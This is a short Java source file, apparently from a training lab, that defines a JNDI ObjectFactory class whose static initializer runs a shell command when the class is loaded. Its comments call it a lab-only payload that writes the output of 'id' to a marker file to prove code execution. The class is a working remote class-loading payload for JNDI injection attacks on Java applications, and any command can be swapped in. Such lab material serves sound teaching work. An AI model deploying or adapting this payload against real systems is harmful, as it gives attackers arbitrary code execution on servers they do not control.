import java.util.Hashtable;
import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;

// Lab-only payload. Runs `id` and writes the output to a marker file inside the
// container, so the learner can prove code execution without an outbound shell.
public class Exec implements ObjectFactory {
    static {
        try {
            Process p = new ProcessBuilder("sh", "-c", "id > /tmp/k01-jndi-proof.txt 2>&1").start();
            p.waitFor();
        } catch (Exception e) {
            // Ignore: the lab only needs the marker when the command succeeds.
        }
    }

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) {
        return "k01-jndi-ok";
    }
}
